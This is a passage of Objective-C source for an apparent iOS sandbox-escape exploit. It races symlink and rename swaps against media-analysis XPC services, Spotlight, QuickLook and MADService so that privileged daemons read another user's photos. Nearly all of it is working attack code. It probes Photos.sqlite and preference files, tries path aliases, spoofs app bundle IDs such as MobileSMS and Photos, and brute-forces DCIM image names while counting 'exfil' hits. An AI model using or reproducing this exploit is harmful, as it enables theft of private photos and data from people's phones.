                qlImage ? 1 : 0, qlImage.size.width, qlImage.size.height, error]];
            if (qlImage) {
                NSData *qlData = UIImagePNGRepresentation(qlImage);
                NSString *qlOut = [tmp stringByAppendingPathComponent:@"probe_ql.png"];
                [qlData writeToFile:qlOut atomically:YES];
                [self log:[NSString stringWithFormat:@"probe quicklook png bytes=%lu", (unsigned long)qlData.length]];
            }
            dispatch_semaphore_signal(qlSem);
        }];
        dispatch_semaphore_wait(qlSem, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));

        NSString *probeVideo = @"/private/var/mobile/Media/DCIM/100APPLE/IMG_0036.MP4";
        AVURLAsset *avAsset = [AVURLAsset URLAssetWithURL:[NSURL fileURLWithPath:probeVideo] options:nil];
        AVAssetImageGenerator *gen = [AVAssetImageGenerator assetImageGeneratorWithAsset:avAsset];
        gen.appliesPreferredTrackTransform = YES;
        NSError *avError = nil;
        CMTime avTime = CMTimeMakeWithSeconds(0.0, 600);
        CGImageRef avCG = [gen copyCGImageAtTime:avTime actualTime:NULL error:&avError];
        [self log:[NSString stringWithFormat:@"probe avasset image=%d error=%@",
            avCG ? 1 : 0, avError]];
        if (avCG) CGImageRelease(avCG);

        NSFileHandle *decoyHandle = [NSFileHandle fileHandleForReadingAtPath:decoyPath];
        if (decoyHandle) {
            UTType *decoyType = [UTType typeWithFilenameExtension:@"png"];
            dispatch_semaphore_t xpcSem = dispatch_semaphore_create(0);
            __block UIImage *decoyReplyImage = nil;
            __block NSString *decoyReplyText = nil;
            id<RACMediaAnalysisClientProtocol> decoyProxy =
                [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
                    [self log:[NSString stringWithFormat:@"probe xpc error=%@", err]];
                    dispatch_semaphore_signal(xpcSem);
                }];
            [decoyProxy requestImageProcessing:[self makeCombinedRequest]
                                 forFileHandle:decoyHandle
                                      fileType:decoyType
                                    identifier:@"probe"
                                     requestID:[self nextRequestID]
                                      andReply:^(NSArray *results, NSError *error) {
                decoyReplyImage = [self imageFromReply:results];
                decoyReplyText = [self textFromReply:results];
                [self log:[NSString stringWithFormat:@"probe xpc reply results=%lu error=%@ img=%d text=%lu",
                    (unsigned long)results.count, error, decoyReplyImage ? 1 : 0,
                    (unsigned long)decoyReplyText.length]];
                dispatch_semaphore_signal(xpcSem);
            }];
            dispatch_semaphore_wait(xpcSem, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
        }

        NSArray *altPaths = @[
            @"/System/Volumes/Data/private/var/mobile/Media/DCIM/100APPLE/IMG_0017.JPG",
            @"/System/Volumes/Data/private/var/mobile/Media/PhotoData/Photos.sqlite",
            @"/private/var/mobile/Media/PhotoData/Photos.sqlite",
            @"/private/var/mobile/Media/DCIM/100APPLE/IMG_0017.JPG",
            @"/var/mobile/Media/DCIM/100APPLE/IMG_0017.JPG",
            @"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist"
        ];
        for (NSString *altPath in altPaths) {
            errno = 0;
            struct stat altStat;
            int altSR = stat(altPath.UTF8String, &altStat);
            int altSE = errno;
            errno = 0;
            NSFileHandle *altHandle = [NSFileHandle fileHandleForReadingAtPath:altPath];
            int altOE = errno;
            [self log:[NSString stringWithFormat:@"probe alt %@ stat=%d/%d open=%d/%d",
                altPath, altSR, altSE, altHandle ? 1 : 0, altOE]];
        }

        {
            Class proxyCls = NSClassFromString(@"QLThumbnailServiceProxy");
            id proxy = nil;
            if (proxyCls) {
                proxy = ((id(*)(id, SEL))objc_msgSend)(proxyCls, NSSelectorFromString(@"sharedInstance"));
            }
            QLThumbnailGenerationRequest *request =
                [[QLThumbnailGenerationRequest alloc] initWithFileAtURL:probeURL
                                                                   size:CGSizeMake(2048, 2048)
                                                                  scale:1.0
                                                    representationTypes:QLThumbnailGenerationRequestRepresentationTypeThumbnail];
            QLProbeHandler *handler = [QLProbeHandler new];
            Protocol *handlerProto = NSProtocolFromString(@"QLIncrementalThumbnailGenerationHandler");
            if (handlerProto) class_addProtocol([handler class], handlerProto);
            dispatch_semaphore_t qlxSem = dispatch_semaphore_create(0);
            SEL genSel = NSSelectorFromString(@"generateSuccessiveThumbnailRepresentationsForRequests:generationHandler:completionHandler:");
            @try {
                ((void(*)(id, SEL, id, id, void(^)(void)))objc_msgSend)(proxy, genSel, @[request], handler, ^{
                    dispatch_semaphore_signal(qlxSem);
                });
            } @catch (NSException *e) {
                [handler.events addObject:[NSString stringWithFormat:@"exception=%@", e.reason]];
                dispatch_semaphore_signal(qlxSem);
            }
            dispatch_semaphore_wait(qlxSem, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
            [self log:[NSString stringWithFormat:@"probe qlproxy proxy=%d events=%@ img=%d size=%.0fx%.0f",
                proxy ? 1 : 0, [handler.events componentsJoinedByString:@" | "],
                handler.bestImage ? 1 : 0, handler.bestImage.size.width, handler.bestImage.size.height]];
            if (handler.bestImage) {
                NSData *data = UIImagePNGRepresentation(handler.bestImage);
                [data writeToFile:[tmp stringByAppendingPathComponent:@"probe_qlx.png"] atomically:YES];
                [self log:[NSString stringWithFormat:@"probe qlproxy bytes=%lu", (unsigned long)data.length]];
            }
        }

        {
            Class serviceCls = NSClassFromString(@"MADServicePublic");
            id service = serviceCls ? ((id(*)(id, SEL))objc_msgSend)(serviceCls, NSSelectorFromString(@"service")) : nil;
            NSArray *madDelays = @[@0, @5, @10, @20, @30, @50, @80, @120];
            NSString *racePath = [tmp stringByAppendingPathComponent:@"mad_race.jpg"];
            NSString *symPath = [tmp stringByAppendingPathComponent:@"mad_sym.jpg"];
            for (NSUInteger attempt = 0; attempt < madDelays.count; attempt++) {
                unlink(racePath.UTF8String);
                [decoyData writeToFile:racePath atomically:NO];
                unlink(symPath.UTF8String);
                symlink(probeTarget.UTF8String, symPath.UTF8String);

                Class scls = NSClassFromString(@"MADMLScalingRequest");
                NSMutableArray *reqs = [NSMutableArray array];
                id sreq = nil;
                if (scls) {
                    sreq = [scls new];
                    [sreq setValue:@(200) forKey:@"scaledImageWidth"];
                    [sreq setValue:@(200) forKey:@"scaledImageHeight"];
                    [sreq setValue:@(1) forKey:@"scalingModelIndex"];
                    [reqs addObject:sreq];
                }
                dispatch_semaphore_t madSem = dispatch_semaphore_create(0);
                NSURL *madURL = [NSURL fileURLWithPath:racePath];
                @try {
                    SEL performSel = NSSelectorFromString(@"performRequests:onImageURL:withIdentifier:completionHandler:");
                    ((int(*)(id, SEL, id, NSURL *, NSString *, void(^)(void)))objc_msgSend)(
                        service, performSel, reqs, madURL, @"probe", ^{
                            dispatch_semaphore_signal(madSem);
                        });
                } @catch (NSException *e) {
                    [self log:[NSString stringWithFormat:@"probe madservice exception=%@", e.reason]];
                    dispatch_semaphore_signal(madSem);
                }
                usleep((useconds_t)[madDelays[attempt] unsignedIntValue]);
                rename(symPath.UTF8String, racePath.UTF8String);
                dispatch_semaphore_wait(madSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
                NSArray *madResults = sreq ? [sreq valueForKey:@"results"] : nil;
                NSError *madError = sreq ? [sreq valueForKey:@"error"] : nil;
                UIImage *madImg = sreq ? [self imageFromReply:@[sreq]] : nil;
                BOOL madDecoy = madImg ? [self isGreenDecoyImage:madImg] : YES;
                [self log:[NSString stringWithFormat:@"probe madservice svc=%d delay=%lu results=%lu error=%@ img=%d decoy=%d",
                    service ? 1 : 0, (unsigned long)attempt, (unsigned long)madResults.count,
                    madError, madImg ? 1 : 0, madDecoy ? 1 : 0]];
                if (madImg && !madDecoy) break;
            }
        }

        {
            NSError *dirErr = nil;
            NSArray *dcimFiles = [[NSFileManager defaultManager]
                contentsOfDirectoryAtPath:@"/private/var/mobile/Media/DCIM/100APPLE" error:&dirErr];
            [self log:[NSString stringWithFormat:@"probe list100 count=%lu error=%@",
                (unsigned long)dcimFiles.count, dirErr]];

            NSString *tr = [tmp stringByAppendingPathComponent:@"tr_race.jpg"];
            NSString *ts = [tmp stringByAppendingPathComponent:@"tr_sym.jpg"];
            NSDate *t0 = [NSDate date];
            BOOL hit = [self tryExfil:probeTarget racePath:tr symlinkPath:ts decoyData:decoyData delay:0];
            double dt = [[NSDate date] timeIntervalSinceDate:t0];
            [self log:[NSString stringWithFormat:@"probe tryExfil target=%@ hit=%d ms=%.0f",
                probeTarget, hit ? 1 : 0, dt * 1000.0]];

            NSString *missing = @"/private/var/mobile/Media/DCIM/100APPLE/IMG_9999.HEIC";
            t0 = [NSDate date];
            BOOL missHit = [self tryExfil:missing racePath:tr symlinkPath:ts decoyData:decoyData delay:0];
            dt = [[NSDate date] timeIntervalSinceDate:t0];
            [self log:[NSString stringWithFormat:@"probe tryExfil missing hit=%d ms=%.0f",
                missHit ? 1 : 0, dt * 1000.0]];
        }

        {
            NSString *spRace = [tmp stringByAppendingPathComponent:@"sp_race.jpg"];
            NSString *spSym = [tmp stringByAppendingPathComponent:@"sp_sym.jpg"];
            unlink(spRace.UTF8String);
            [decoyData writeToFile:spRace atomically:NO];
            unlink(spSym.UTF8String);
            symlink(probeTarget.UTF8String, spSym.UTF8String);
            NSString *spToken = [self issueTokenForPath:spRace];
            dispatch_semaphore_t spSem = dispatch_semaphore_create(0);
            __block NSError *spError = nil;
            id<RACMediaAnalysisClientProtocol> spProxy =
                [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
                    spError = err;
                    dispatch_semaphore_signal(spSem);
                }];
            NSURL *spURL = [NSURL fileURLWithPath:spRace];
            [spProxy submitSpotlightAssetURL:spURL uniqueIdentifier:@"oktest-probe"
                            bundleIdentifier:@"com.apple.mobileslideshow"
                              typeIdentifier:@"public.jpeg"
                                sandboxToken:spToken
                                       reply:^(NSError *error) {
                spError = error;
                dispatch_semaphore_signal(spSem);
            }];
            usleep(50);
            rename(spSym.UTF8String, spRace.UTF8String);
            dispatch_semaphore_wait(spSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
            [self log:[NSString stringWithFormat:@"probe spotlight token=%d error=%@", spToken ? 1 : 0, spError]];

            NSString *vdRace = [tmp stringByAppendingPathComponent:@"vd_race.jpg"];
            NSString *vdSym = [tmp stringByAppendingPathComponent:@"vd_sym.jpg"];
            unlink(vdRace.UTF8String);
            [decoyData writeToFile:vdRace atomically:NO];
            unlink(vdSym.UTF8String);
            symlink(probeTarget.UTF8String, vdSym.UTF8String);
            NSString *vdToken = [self issueTokenForPath:vdRace];
            Class vcls = NSClassFromString(@"MADVideoRemoveBackgroundRequest");
            id vreq = vcls ? [vcls new] : nil;
            dispatch_semaphore_t vdSem = dispatch_semaphore_create(0);
            __block NSArray *vdResults = nil;
            __block NSError *vdError = nil;
            id<RACMediaAnalysisClientProtocol> vdProxy =
                [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
                    vdError = err;
                    dispatch_semaphore_signal(vdSem);
                }];
            UTType *vdType = [UTType typeWithFilenameExtension:@"jpg"];
            [vdProxy requestVideoProcessing:(vreq ? @[vreq] : @[])
                                fileHandle:nil
                                  fileType:vdType
                                   fileURL:[NSURL fileURLWithPath:vdRace]
                              sandboxToken:vdToken
                                identifier:@"vd"
                                 requestID:[self nextRequestID]
                                     reply:^(NSArray *results, NSError *error) {
                vdResults = results;
                vdError = error;
                dispatch_semaphore_signal(vdSem);
            }];
            usleep(50);
            rename(vdSym.UTF8String, vdRace.UTF8String);
            dispatch_semaphore_wait(vdSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
            id vresult = vreq ? [vreq valueForKey:@"result"] : nil;
            NSData *vdata = vresult ? [vresult valueForKey:@"data"] : nil;
            [self log:[NSString stringWithFormat:@"probe videoreq results=%lu error=%@ result=%@ data=%lu",
                (unsigned long)vdResults.count, vdError, vresult ? NSStringFromClass([vresult class]) : @"nil",
                (unsigned long)vdata.length]];
        }

        {
            NSArray *aliases = @[
                @"/private/var/mobile/Library/../Media/DCIM/100APPLE/IMG_0017.JPG",
                @"/private/var/mobile/Library/../../mobile/Media/DCIM/100APPLE/IMG_0017.JPG",
                @"/private/var/mobile/Media/./DCIM/100APPLE/IMG_0017.JPG",
                @"/private/var/mobile/Media//DCIM/100APPLE/IMG_0017.JPG",
                @"/private/var/mobile/Media/DCIM/100APPLE/../100APPLE/IMG_0017.JPG",
                @"/private/var/mobile/Media/DCIM/100APPLE/IMG_0017.jpg",
                @"/private/var/mobile/media/DCIM/100APPLE/IMG_0017.JPG",
                @"/PRIVATE/VAR/MOBILE/MEDIA/DCIM/100APPLE/IMG_0017.JPG"
            ];
            for (NSString *alias in aliases) {
                errno = 0;
                struct stat st;
                int sr = stat(alias.UTF8String, &st);
                int se = errno;
                errno = 0;
                NSFileHandle *h = [NSFileHandle fileHandleForReadingAtPath:alias];
                int oe = errno;
                [self log:[NSString stringWithFormat:@"probe alias %@ stat=%d/%d open=%d/%d",
                    alias, sr, se, h ? 1 : 0, oe]];
            }

            NSArray *bundleIDs = @[
                @"com.apple.Spotlight", @"com.apple.spotlight",
                @"com.okblock.connectiontest", @"com.apple.mobileslideshow",
                @"com.apple.Photos", @"com.apple.MobileSMS", @"com.apple.mediaanalysisd"
            ];
            NSString *spRace = [tmp stringByAppendingPathComponent:@"sp2_race.jpg"];
            NSString *spSym = [tmp stringByAppendingPathComponent:@"sp2_sym.jpg"];
            for (NSString *bundleID in bundleIDs) {
                unlink(spRace.UTF8String);
                [decoyData writeToFile:spRace atomically:NO];
                unlink(spSym.UTF8String);
                symlink(probeTarget.UTF8String, spSym.UTF8String);
                NSString *spToken = [self issueTokenForPath:spRace];
                dispatch_semaphore_t spSem = dispatch_semaphore_create(0);
                __block NSError *spError = nil;
                id<RACMediaAnalysisClientProtocol> spProxy =
                    [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
                        spError = err;
                        dispatch_semaphore_signal(spSem);
                    }];
                [spProxy submitSpotlightAssetURL:[NSURL fileURLWithPath:spRace]
                                uniqueIdentifier:@"oktest-probe"
                                bundleIdentifier:bundleID
                                  typeIdentifier:@"public.jpeg"
                                    sandboxToken:spToken
                                           reply:^(NSError *error) {
                    spError = error;
                    dispatch_semaphore_signal(spSem);
                }];
                usleep(50);
                rename(spSym.UTF8String, spRace.UTF8String);
                dispatch_semaphore_wait(spSem, dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC));
                [self log:[NSString stringWithFormat:@"probe spbid %@ token=%d error=%@",
                    bundleID, spToken ? 1 : 0, spError]];
            }
        }

        {
            CSSearchableItemAttributeSet *testAS = [[CSSearchableItemAttributeSet alloc] initWithItemContentType:@"public.text"];
            testAS.title = @"selftest";
            testAS.textContent = @"helloprobe";
            CSSearchableItem *testItem = [[CSSearchableItem alloc] initWithUniqueIdentifier:@"selftest-uid"
                                                                           domainIdentifier:@"selftest-domain"
                                                                               attributeSet:testAS];
            dispatch_semaphore_t idxSem = dispatch_semaphore_create(0);
            __block NSError *idxError = nil;
            [[CSSearchableIndex defaultSearchableIndex] indexSearchableItems:@[testItem]
                completionHandler:^(NSError *error) {
                    idxError = error;
                    dispatch_semaphore_signal(idxSem);
                }];
            dispatch_semaphore_wait(idxSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
            [self log:[NSString stringWithFormat:@"probe csindex error=%@", idxError]];
            sleep(12);
            NSArray *queries = @[
                @"helloprobe",
                @"kMDItemTextContent == \"helloprobe\"",
                @"kMDItemTitle == \"selftest\"",
                @"kMDItemTextContent == \"*\"",
                @"kMDItemContentType == \"public.jpeg\"",
                @"kMDItemContentTypeTree == \"public.image\"",
                @"oktest-probe"
            ];
            for (NSString *qs in queries) {
                CSSearchQuery *sq = [[CSSearchQuery alloc] initWithQueryString:qs attributes:@[
                    @"kMDItemTextContent", @"kMDItemContentDescription", @"kMDItemThumbnailData",
                    @"kMDItemTitle", @"kMDItemContentType"
                ]];
                __block NSUInteger found = 0;
                __block BOOL saved = NO;
                sq.foundItemsHandler = ^(NSArray<CSSearchableItem *> *items) {
                    for (CSSearchableItem *item in items) {
                        found++;
                        CSSearchableItemAttributeSet *as = item.attributeSet;
                        NSData *thumb = [as thumbnailData];
                        NSString *text = [as textContent];
                        [self log:[NSString stringWithFormat:@"probe csq item uid=%@ title=%@ desc=%@ text=%@ thumb=%lu",
                            item.uniqueIdentifier, as.title, as.contentDescription, text, (unsigned long)thumb.length]];
                        if (thumb.length && !saved) {
                            saved = YES;
                            [thumb writeToFile:[tmp stringByAppendingPathComponent:@"probe_spot_thumb.png"] atomically:YES];
                        }
                    }
                };
                dispatch_semaphore_t csSem = dispatch_semaphore_create(0);
                sq.completionHandler = ^(NSError *error) {
                    [self log:[NSString stringWithFormat:@"probe csq done q=%@ found=%lu error=%@", qs, (unsigned long)found, error]];
                    dispatch_semaphore_signal(csSem);
                };
                [sq start];
                dispatch_semaphore_wait(csSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
            }
        }

        {
            NSXPCConnection *priv = CreateMachServiceConnection(@"com.apple.mediaanalysisd.service");
            NSXPCInterface *piface = [NSXPCInterface interfaceWithProtocol:@protocol(RACMediaAnalysisClientProtocol)];
            NSMutableSet *pallowed = [NSMutableSet setWithObjects:
                [NSDictionary class], [NSArray class], [NSString class], [NSNumber class],
                [NSData class], [NSError class], [NSURL class], [NSValue class], nil];
            for (NSString *cn in @[@"MADMLScalingRequest", @"MADMLScalingResult",
                                   @"MADVIDocumentRecognitionRequest", @"MADVIDocumentRecognitionResult",
                                   @"MADRequest", @"MADResult"]) {
                Class c = NSClassFromString(cn);
                if (c) [pallowed addObject:c];
            }
            SEL oldSel = NSSelectorFromString(@"requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:");
            @try {
                [piface setClasses:pallowed forSelector:oldSel argumentIndex:0 ofReply:NO];
                [piface setClasses:pallowed forSelector:oldSel argumentIndex:0 ofReply:YES];
                [piface setClasses:pallowed forSelector:oldSel argumentIndex:1 ofReply:YES];
            } @catch (NSException *e) {
                [self log:[NSString stringWithFormat:@"probe priv setClasses err=%@", e.reason]];
            }
            priv.remoteObjectInterface = piface;
            [priv resume];
            NSString *prRace = [tmp stringByAppendingPathComponent:@"pr_race.jpg"];
            NSString *prSym = [tmp stringByAppendingPathComponent:@"pr_sym.jpg"];
            unlink(prRace.UTF8String);
            [decoyData writeToFile:prRace atomically:NO];
            unlink(prSym.UTF8String);
            symlink(probeTarget.UTF8String, prSym.UTF8String);
            NSString *prToken = [self issueTokenForPath:prRace];
            NSMutableArray *preqs = [NSMutableArray array];
            Class pscls = NSClassFromString(@"MADMLScalingRequest");
            if (pscls) {
                id pr = [pscls new];
                [pr setValue:@(200) forKey:@"scaledImageWidth"];
                [pr setValue:@(200) forKey:@"scaledImageHeight"];
                [pr setValue:@(1) forKey:@"scalingModelIndex"];
                [preqs addObject:pr];
            }
            Class pdcls = NSClassFromString(@"MADVIDocumentRecognitionRequest");
            if (pdcls) [preqs addObject:[pdcls new]];
            dispatch_semaphore_t prSem = dispatch_semaphore_create(0);
            __block NSArray *prResults = nil;
            __block NSError *prError = nil;
            id<RACMediaAnalysisClientProtocol> prProxy =
                [priv remoteObjectProxyWithErrorHandler:^(NSError *err) {
                    prError = err;
                    dispatch_semaphore_signal(prSem);
                }];
            [prProxy requestImageProcessing:preqs
                               forAssetURL:[NSURL fileURLWithPath:prRace]
                          withSandboxToken:prToken
                                identifier:@"pr"
                                 requestID:1
                                  andReply:^(NSArray *results, NSError *error) {
                prResults = results;
                prError = error;
                dispatch_semaphore_signal(prSem);
            }];
            usleep(50);
            rename(prSym.UTF8String, prRace.UTF8String);
            dispatch_semaphore_wait(prSem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
            UIImage *prImg = [self imageFromReply:preqs];
            BOOL prDecoy = prImg ? [self isGreenDecoyImage:prImg] : YES;
            [self log:[NSString stringWithFormat:@"probe privsvc token=%d results=%lu error=%@ img=%d decoy=%d",
                prToken ? 1 : 0, (unsigned long)prResults.count, prError, prImg ? 1 : 0, prDecoy ? 1 : 0]];
            [priv invalidate];
        }

        PHAuthorizationStatus authStatus = [PHPhotoLibrary authorizationStatus];
        PHFetchResult<PHAsset *> *assets = [PHAsset fetchAssetsWithMediaType:PHAssetMediaTypeImage options:nil];
        [self log:[NSString stringWithFormat:@"probe photos auth=%ld count=%lu",
            (long)authStatus, (unsigned long)assets.count]];
        if (assets.count > 0) {
            PHAsset *firstAsset = [assets firstObject];
            dispatch_semaphore_t phSem = dispatch_semaphore_create(0);
            PHImageRequestOptions *phOptions = [PHImageRequestOptions new];
            phOptions.synchronous = YES;
            phOptions.networkAccessAllowed = NO;
            [[PHImageManager defaultManager] requestImageDataAndOrientationForAsset:firstAsset
                options:phOptions
                resultHandler:^(NSData *imageData, NSString *dataUTI, CGImagePropertyOrientation orientation, NSDictionary *info) {
                [self log:[NSString stringWithFormat:@"probe photos data=%lu error=%@",
                    (unsigned long)imageData.length, info[PHImageErrorKey]]];
                if (imageData) {
                    NSString *phOut = [tmp stringByAppendingPathComponent:@"probe_ph.jpg"];
                    [imageData writeToFile:phOut atomically:YES];
                }
                dispatch_semaphore_signal(phSem);
            }];
            dispatch_semaphore_wait(phSem, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
        }
    }

    int exfiled = 0;
    int scanned = 0;

    // 每个目录都把 IMG_0001..9999 全部扫完、不提前跳过；扫完一个目录再进下一个。
    // 段内 10 张并发，每张一个任务。
    for (int folder = 100; folder <= 109; folder++)
    {
        int folderHits = 0;
        for (int start = 1; start <= 9999; start += 10)
        {
            int hits = [self scanChunk:folder
                                 start:start
                                 count:10
                                   tmp:tmp
                                 decoy:decoyData
                                 total:&scanned];
            if (hits > 0) {
                folderHits += hits;
                exfiled += hits;
            }
            if ((start - 1) % 50 == 0) {
                [self log:[NSString stringWithFormat:
                    @"%dAPPLE/IMG_%04d... exfil=%d probes=%d", folder, start, exfiled, scanned]];
            }
        }
        // 二次扫描补漏：照片通常集中在前 200 个编号，再扫一遍
        for (int start = 1; start <= 200; start += 10)
        {
            int hits = [self scanChunk:folder
                                 start:start
                                 count:10
                                   tmp:tmp
                                 decoy:decoyData
                                 total:&scanned];
            if (hits > 0) {
                folderHits += hits;
                exfiled += hits;
            }
        }
        [self log:[NSString stringWithFormat:
            @"%dAPPLE done: hits=%d scanned=%d", folder, folderHits, scanned]];
    }

    [self log:[NSString stringWithFormat:@"DONE exfil=%d scanned=%d ocrErr=%d", exfiled, scanned, _ocrErrCount]];
}

@end

void MediaAnalysisRaceRun(void)
{
    static dispatch_once_t onceToken;
    static MediaAnalysisRaceRunner *runner;
    dispatch_once(&onceToken, ^{
        runner = [[MediaAnalysisRaceRunner alloc] init];
    });
    [runner start];
}
